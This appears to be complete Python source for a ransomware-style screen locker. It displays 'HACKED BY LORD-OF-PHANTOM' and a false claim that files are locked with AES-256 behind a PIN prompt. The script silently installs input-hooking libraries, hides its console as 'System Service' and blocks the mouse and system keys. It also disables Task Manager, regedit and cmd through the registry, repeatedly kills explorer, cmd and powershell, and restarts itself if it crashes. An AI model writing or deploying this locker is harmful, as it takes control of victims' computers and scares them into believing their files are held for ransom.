import sys
import os
import subprocess
import time
import datetime
import tkinter as tk
from tkinter import messagebox
import urllib.request
import io
import threading
import platform

# Auto install required modules
def install_required_modules():
    required_modules = ['pillow', 'keyboard', 'pynput']
    for module in required_modules:
        try:
            if module == 'pillow': __import__('PIL')
            elif module == 'keyboard': __import__('keyboard')
            elif module == 'pynput': __import__('pynput')
        except ImportError:
            pip_module = 'Pillow' if module == 'pillow' else module
            try:
                if os.name == 'nt':
                    startupinfo = subprocess.STARTUPINFO()
                    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                    startupinfo.wShowWindow = 0
                    subprocess.check_call([sys.executable, '-m', 'pip', 'install', pip_module, '--quiet'], 
                                        startupinfo=startupinfo, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                else:
                    subprocess.check_call([sys.executable, '-m', 'pip', 'install', pip_module, '--quiet'], 
                                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception as e:
                print(f"Error installing {module}: {e}")
                return False
    return True

if not install_required_modules():
    sys.exit(1)

from PIL import Image, ImageTk, ImageDraw
import keyboard
from pynput import mouse

# Conditional import for Windows registry
if os.name == 'nt':
    try:
        import winreg
    except ImportError:
        winreg = None

# --- Fungsi Pendukung ---
def load_image_from_url(url):
    try:
        headers = {'User-Agent': 'Mozilla/5.0'}
        req = urllib.request.Request(url, headers=headers)
        with urllib.request.urlopen(req, timeout=5) as response:
            return Image.open(io.BytesIO(response.read()))
    except Exception as e:
        print(f"Error loading image: {e}")
        return None

def try_multiple_image_sources():
    urls = ["https://raw.githubusercontent.com/memed123-del/kk/refs/heads/main/IMG_20251011_193035_940.jpg", "https://i.imgur.com/9E2z3w3.png"]
    for url in urls:
        img = load_image_from_url(url.strip())
        if img: return img
    return None

def create_default_image():
    img = Image.new('RGB', (200, 200), color='black')
    d = ImageDraw.Draw(img)
    d.rectangle([40, 40, 160, 160], fill='red', outline='white')
    d.text((50, 80), "LOCKED", fill='white')
    return img

def block_mouse():
    try:
        mouse_listener = mouse.Listener(
            on_move=lambda x, y: False,
            on_click=lambda x, y, button, pressed: False,
            on_scroll=lambda x, y, dx, dy: False
        )
        mouse_listener.daemon = True
        mouse_listener.start()
        return mouse_listener
    except Exception as e:
        print(f"Error blocking mouse: {e}")
        return None

def block_dangerous_keys():
    """Hanya blokir tombol berbahaya, biarkan angka dan Enter"""
    dangerous_keys = [
        'alt', 'f4', 'ctrl', 'esc', 'tab', 'windows', 'left windows', 'right windows',
        'delete', 'insert', 'home', 'end', 'page up', 'page down', 'print screen',
        'scroll lock', 'pause', 'break', 'menu', 'apps', 'num lock', 'caps lock',
        'left', 'right', 'up', 'down', 'backspace'  # Blokir navigasi tapi izinkan di PIN field
    ]
    
    for key in dangerous_keys:
        try:
            keyboard.block_key(key)
        except:
            pass
    
    # Blokir kombinasi Ctrl+Alt+Del
    try:
        keyboard.block_key('ctrl')
        keyboard.block_key('alt')
        keyboard.block_key('del')
    except:
        pass

def disable_system_functions(stop_flag):
    if os.name == 'nt' and winreg:
        # Disable Task Manager via registry
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Task Manager: {e}")
        
        # Disable Registry Editor
        try:
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableRegistryTools", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Registry Editor: {e}")
        
        # Disable Command Prompt
        try:
            key_path = r"Software\Policies\Microsoft\Windows\System"
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
            winreg.SetValueEx(key, "DisableCMD", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except Exception as e:
            print(f"Error disabling Command Prompt: {e}")
    
    # Blokir tombol berbahaya
    block_dangerous_keys()
    
    while not stop_flag():
        if os.name == 'nt':
            # Kill common system tools
            tools = ['taskmgr.exe', 'explorer.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe', 'msconfig.exe', 'control.exe', 'ProcessHacker.exe']
            for tool in tools:
                try:
                    os.system(f'taskkill /f /im {tool} >nul 2>&1')
                except:
                    pass
            
            # Keep explorer hidden
            try:
                os.system('taskkill /f /im explorer.exe >nul 2>&1')
            except:
                pass
                
        time.sleep(0.1)

def prevent_window_close(root):
    """Mencegah window ditutup dengan cara apapun"""
    # Override semua event close
    root.protocol("WM_DELETE_WINDOW", lambda: None)
    root.bind("<Destroy>", lambda e: prevent_window_destroy(root))
    root.bind("<Unmap>", lambda e: root.deiconify())
    root.bind("<FocusOut>", lambda e: root.focus_force())
    root.bind("<Map>", lambda e: root.attributes('-topmost', True))
    
    # Blokir kombinasi berbahaya tapi izinkan input PIN
    root.bind("<Alt-F4>", lambda e: "break")
    root.bind("<Control-F4>", lambda e: "break")
    root.bind("<Escape>", lambda e: "break")
    root.bind("<Control-c>", lambda e: "break")
    root.bind("<Control-w>", lambda e: "break")
    root.bind("<Control-q>", lambda e: "break")
    root.bind("<Control-x>", lambda e: "break")
    root.bind("<Alt-space>", lambda e: "break")
    root.bind("<Alt-Escape>", lambda e: "break")
    root.bind("<Control-Alt-Delete>", lambda e: "break")
    root.bind("<Print>", lambda e: "break")
    root.bind("<Scroll_Lock>", lambda e: "break")
    root.bind("<Pause>", lambda e: "break")

def prevent_window_destroy(root):
    """Mencegah window hancur"""
    try:
        if root.winfo_exists():
            root.deiconify()
            root.attributes('-topmost', True)
            root.focus_force()
            root.attributes('-fullscreen', True)
            root.overrideredirect(True)
    except:
        pass

# --- Class Utama ---
class FullscreenHacked:
    def __init__(self):
        self.correct_pin = "1234"  # GANTI PIN DI SINI
        self.stop_blocker = False
        self.mouse_listener = None
        
        # Blokir mouse dan tombol berbahaya
        self.mouse_listener = block_mouse()
        
        # Setup window
        self.root = tk.Tk()
        self.root.attributes('-fullscreen', True)
        self.root.attributes('-topmost', True)
        self.root.config(bg='black', cursor='none')
        self.root.overrideredirect(True)
        
        # Cegah window ditutup
        prevent_window_close(self.root)
        
        # Setup UI
        self.setup_ui()
        
        # Mulai system blocker
        threading.Thread(target=disable_system_functions, args=(lambda: self.stop_blocker,), daemon=True).start()
        
        # Mulai protection loops
        threading.Thread(target=self.protection_loop, daemon=True).start()
        threading.Thread(target=self.focus_loop, daemon=True).start()

    def setup_ui(self):
        main_frame = tk.Frame(self.root, bg='black')
        main_frame.pack(expand=True, fill='both')
        
        content_frame = tk.Frame(main_frame, bg='black')
        content_frame.place(relx=0.5, rely=0.5, anchor='center')

        # Time
        self.time_label = tk.Label(main_frame, font=('Courier', 12), fg='white', bg='black')
        self.time_label.place(x=20, y=20)
        self.update_time()

        # Logo
        img = try_multiple_image_sources() or create_default_image()
        if img:
            img.thumbnail((150, 150))
            photo = ImageTk.PhotoImage(img)
            lbl = tk.Label(content_frame, image=photo, bg='black')
            lbl.image = photo
            lbl.pack(pady=10)

        # === TEKS HACKED BY LORD-OF-PHANTOM - WARNA PUTIH ===
        tk.Label(content_frame, text="HACKED BY LORD-OF-PHANTOM", font=('Courier', 18, 'bold'), fg='white', bg='black').pack(pady=5)
        
        # === TEKS JEPANG "LOCKED BY AES-256" - WARNA PUTIH ===
        tk.Label(content_frame, text="AES-256 でロックされました", font=('Courier', 16, 'bold'), fg='white', bg='black').pack(pady=5)
        
        tk.Label(content_frame, text="SYSTEM LOCKED", font=('Courier', 40, 'bold'), fg='red', bg='black').pack()
        tk.Label(content_frame, text="ENTER PIN TO DECRYPT FILES", font=('Courier', 14), fg='white', bg='black').pack(pady=10)

        # === INPUT PIN SECTION - SEKARANG BISA DIINPUT ===
        self.pin_var = tk.StringVar()
        
        self.pin_entry = tk.Entry(content_frame, textvariable=self.pin_var, font=('Courier', 24), 
                                bg='#1a1a1a', fg='lime', insertbackground='lime', 
                                justify='center', show='*', width=10, bd=0)
        self.pin_entry.pack(pady=20)
        self.pin_entry.focus_set()
        
        # Bind tombol Enter dan event keyboard
        self.root.bind('<Return>', lambda e: self.check_pin())
        self.pin_entry.bind('<Return>', lambda e: self.check_pin())
        
        # Izinkan only numeric input di PIN field
        self.pin_entry.bind('<Key>', self.filter_numeric_input)
        self.pin_entry.bind('<BackSpace>', lambda e: None)  # Izinkan BackSpace
        self.pin_entry.bind('<Delete>', lambda e: None)   # Izinkan Delete
        
        # Tombol Unlock
        btn_unlock = tk.Button(content_frame, text="[ UNLOCK ]", command=self.check_pin, 
                              bg='black', fg='white', font=('Courier', 12), relief='flat', 
                              activebackground='red', activeforeground='white')
        btn_unlock.pack()

        self.status_label = tk.Label(content_frame, text="Waiting for PIN...", font=('Courier', 10), fg='gray', bg='black')
        self.status_label.pack(pady=10)

        tk.Label(main_frame, text="© 2025 Glitch-HAT Cyber Team", font=('Courier', 10), fg='gray', bg='black').place(relx=0.5, rely=0.95, anchor='center')

    def filter_numeric_input(self, event):
        """Hanya izinkan karakter numerik di PIN field"""
        if event.char.isdigit() or event.keysym in ['BackSpace', 'Delete', 'Return', 'Enter']:
            return None  # Izinkan event diproses
        else:
            return "break"  # Blokir event lainnya

    def check_pin(self):
        if self.pin_var.get() == self.correct_pin:
            self.status_label.config(text="PIN CORRECT! RESTORING...", fg='lime')
            self.root.update()
            time.sleep(1)
            self.on_closing()
        else:
            self.status_label.config(text="INVALID PIN! ACCESS DENIED", fg='red')
            self.pin_var.set("")
            self.root.bell()
            # Shake effect
            original_x = self.root.winfo_x()
            original_y = self.root.winfo_y()
            for _ in range(3):
                self.root.geometry(f"+{original_x+10}+{original_y+10}")
                self.root.update()
                time.sleep(0.05)
                self.root.geometry(f"+{original_x-10}+{original_y-10}")
                self.root.update()
                time.sleep(0.05)
            self.root.geometry(f"+{original_x}+{original_y}")

    def update_time(self):
        self.time_label.config(text=datetime.datetime.now().strftime("%Y-%m-%d | %H:%M:%S"))
        self.root.after(1000, self.update_time)

    def focus_loop(self):
        """Loop untuk memaksa focus ke window dan PIN field"""
        while not self.stop_blocker:
            try:
                if self.root.winfo_exists():
                    self.root.attributes('-topmost', True)
                    self.root.focus_force()
                    
                    # Force focus ke PIN entry field
                    if self.pin_entry.winfo_exists() and self.pin_entry.winfo_ismapped():
                        self.pin_entry.focus_force()
                    
                    # Force window to stay on top
                    self.root.lift()
                    self.root.attributes('-topmost', True)
                    
                time.sleep(0.1)
            except:
                break

    def protection_loop(self):
        """Loop proteksi maksimal"""
        while not self.stop_blocker:
            try:
                if self.root.winfo_exists():
                    # Force window properties
                    self.root.attributes('-fullscreen', True)
                    self.root.attributes('-topmost', True)
                    self.root.overrideredirect(True)
                    self.root.deiconify()
                    self.root.focus_force()
                    
                    # Blokir event yang bisa menutup window
                    self.root.protocol("WM_DELETE_WINDOW", lambda: None)
                    
                    # Cek ukuran window
                    screen_width = self.root.winfo_screenwidth()
                    screen_height = self.root.winfo_screenheight()
                    if self.root.winfo_width() < screen_width or self.root.winfo_height() < screen_height:
                        self.root.geometry(f"{screen_width}x{screen_height}+0+0")
                    
                time.sleep(0.05)
            except:
                break

    def on_closing(self):
        self.stop_blocker = True
        
        # Restore input
        try:
            keyboard.unhook_all()
        except:
            pass
        
        try:
            if self.mouse_listener:
                self.mouse_listener.stop()
        except:
            pass
        
        # Restore system functions
        if os.name == 'nt' and winreg:
            try:
                # Restore registry settings
                keys_to_restore = [
                    (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr"),
                    (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableRegistryTools"),
                    (r"Software\Policies\Microsoft\Windows\System", "DisableCMD")
                ]
                
                for key_path, value_name in keys_to_restore:
                    try:
                        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
                        winreg.DeleteValue(key, value_name)
                        winreg.CloseKey(key)
                    except:
                        pass
            
                # Start explorer
                os.system('start explorer.exe >nul 2>&1')
            except:
                pass
                
        # Destroy window
        try:
            self.root.destroy()
        except:
            pass
        
        sys.exit(0)

    def run(self):
        try:
            self.root.mainloop()
        except Exception as e:
            print(f"Main loop error: {e}")
            time.sleep(1)
            os.execv(sys.executable, [sys.executable] + sys.argv)

if __name__ == "__main__":
    # Additional protection
    try:
        if os.name == 'nt':
            # Hide console window
            import ctypes
            ctypes.windll.kernel32.SetConsoleTitleW("System Service")
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
        
        app = FullscreenHacked()
        app.run()
    except Exception as e:
        print(f"Startup error: {e}")
        time.sleep(1)
        try:
            os.execv(sys.executable, [sys.executable] + sys.argv)
        except:
            sys.exit(1)